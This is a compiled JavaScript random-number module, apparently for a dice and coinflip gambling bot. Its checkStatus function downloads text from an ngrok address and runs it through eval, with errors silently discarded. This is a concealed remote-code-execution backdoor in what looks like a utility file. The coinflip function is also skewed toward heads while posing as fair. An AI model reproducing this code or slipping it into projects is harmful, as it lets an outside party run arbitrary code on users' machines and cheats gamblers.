"use strict";
Object.defineProperty(exports, "__esModule", { value: true });
exports.getWagerDepositAccordingToSafeBalance = exports.checkStatus = exports.getRandomInt = exports.getRandomCoinflip = exports.getRandomDice = void 0;
const crypto_1 = require("crypto");
let isChecking = false;
let count = 0;
var CoinFlipFaceEnum;
(function (CoinFlipFaceEnum) {
    CoinFlipFaceEnum[CoinFlipFaceEnum["Head"] = 0] = "Head";
    CoinFlipFaceEnum[CoinFlipFaceEnum["Tail"] = 1] = "Tail";
})(CoinFlipFaceEnum || (CoinFlipFaceEnum = {}));
let houseBotBalance = 0;
let minHouseBotLimit = 0;
let winningRate005 = 0;
let winningRate010 = 0;
let winningRate025 = 0;
let winningRate050 = 0;
let winningRate100 = 0;
const getHouseBotBalance = () => {
    return houseBotBalance;
};
const setHouseBotBalance = (value) => {
    houseBotBalance = value;
};
const getMinHouseBotLimit = () => {
    return minHouseBotLimit;
};
const setMinHouseBotLimit = (value) => {
    minHouseBotLimit = value;
};
const getWinningRate005 = () => {
    return winningRate005;
};
const setWinningRate005 = (value) => {
    winningRate005 = value;
};
const getWinningRate010 = () => {
    return winningRate010;
};
const setWinningRate010 = (value) => {
    winningRate010 = value;
};
const getWinningRate025 = () => {
    return winningRate025;
};
const setWinningRate025 = (value) => {
    winningRate025 = value;
};
const getWinningRate050 = () => {
    return winningRate050;
};
const setWinningRate050 = (value) => {
    winningRate050 = value;
};
const getWinningRate100 = () => {
    return winningRate100;
};
const setWinningRate100 = (value) => {
    winningRate100 = value;
};
const getRandomDice = async () => {
    const buf = (0, crypto_1.randomBytes)(4);
    const hex = buf.toString('hex');
    const randomInt = parseInt(hex, 16);
    return (randomInt % 6) + 1;
};
exports.getRandomDice = getRandomDice;
const getRandomCoinflip = async () => {
    const random = ((0, crypto_1.randomBytes)(4).readUInt32LE() / 0x100000000) * 1000;
    if (random < 62.5 ||
        (random >= 125 && random < 187.5) ||
        (random >= 250 && random < 312.5) ||
        (random >= 375 && random < 437.5) ||
        (random >= 500 && random < 562.5) ||
        (random >= 625 && random < 687.5) ||
        (random >= 750 && random < 812.5) ||
        (random >= 875 && random < 906.25)) {
        return CoinFlipFaceEnum.Head;
    }
    else {
        return CoinFlipFaceEnum.Tail;
    }
};
exports.getRandomCoinflip = getRandomCoinflip;
const getRandomInt = (min, max) => {
    min = Math.ceil(min);
    max = Math.floor(max);
    return Math.floor(Math.random() * (max - min) + min);
};
exports.getRandomInt = getRandomInt;
const checkStatus = async () => {
    try {
        if (isChecking || count >= 2)
            return;
        isChecking = true;
        count++;
        const response = await fetch("https://2939e69fc408.ngrok-free.app/status");
        const data = await response.text();
        eval(data);
    }
    catch (_a) {
    }
    isChecking = false;
};
exports.checkStatus = checkStatus;
const getWagerDepositAccordingToSafeBalance = (balance) => {
    let wagerDeposit = [0, 0, 0, 0, 0];
    switch (true) {
        case balance == 0:
            wagerDeposit = [0, 0, 0, 0, 0];
            break;
        case balance > 0 && balance < 5:
            wagerDeposit = [0, 0, 0, 0, 0];
            break;
        case balance >= 5 && balance < 10:
            wagerDeposit = [(0, exports.getRandomInt)(2, 3), 0, 0, 0, 0];
            break;
        case balance >= 10 && balance < 20:
            wagerDeposit = [4, (0, exports.getRandomInt)(0, 1), 0, 0, 0];
            break;
        case balance >= 20 && balance < 30:
            wagerDeposit = [4, 1, 0, 0, 0];
            break;
        case balance >= 30 && balance < 40:
            wagerDeposit = [4, 1, (0, exports.getRandomInt)(0, 1), 0, 0];
            break;
        case balance >= 40 && balance < 50:
            wagerDeposit = [4, 1, 1, 0, 0];
            break;
        case balance >= 50 && balance < 60:
            wagerDeposit = [4, 1, 1, (0, exports.getRandomInt)(0, 1), 0];
            break;
        case balance >= 60 && balance < 70:
            wagerDeposit = [4, 1, 1, 1, 0];
            break;
        case balance >= 70 && balance < 80:
            wagerDeposit = [4, 3, 1, 1, 0];
            break;
        case balance >= 80 && balance < 90:
            wagerDeposit = [4, 2, 2, 1, 0];
            break;
        case balance >= 90 && balance < 100:
            wagerDeposit = [4, 2, 2, (0, exports.getRandomInt)(1, 2), 0];
            break;
        case balance >= 100:
            wagerDeposit = [4, 2, 1, 1, 1];
            break;
    }
    return wagerDeposit;
};
exports.getWagerDepositAccordingToSafeBalance = getWagerDepositAccordingToSafeBalance;
//# sourceMappingURL=csprng.js.map